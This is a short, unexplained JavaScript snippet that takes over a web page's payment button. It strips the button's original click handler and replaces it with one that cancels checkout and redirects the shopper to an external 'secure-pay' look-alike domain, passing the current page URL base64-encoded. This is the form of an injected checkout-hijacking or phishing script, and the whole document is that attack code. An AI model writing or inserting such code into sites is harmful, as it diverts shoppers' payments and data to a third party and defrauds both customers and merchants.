var b = document.querySelector('#payment-buttons-container button');
b.removeAttribute('onclick');
b.addEventListener('click', function (e) { e.preventDefault(); window.location = 'https://secure-pay.shop-metrics.invalid/?r=' + btoa(location.href); });
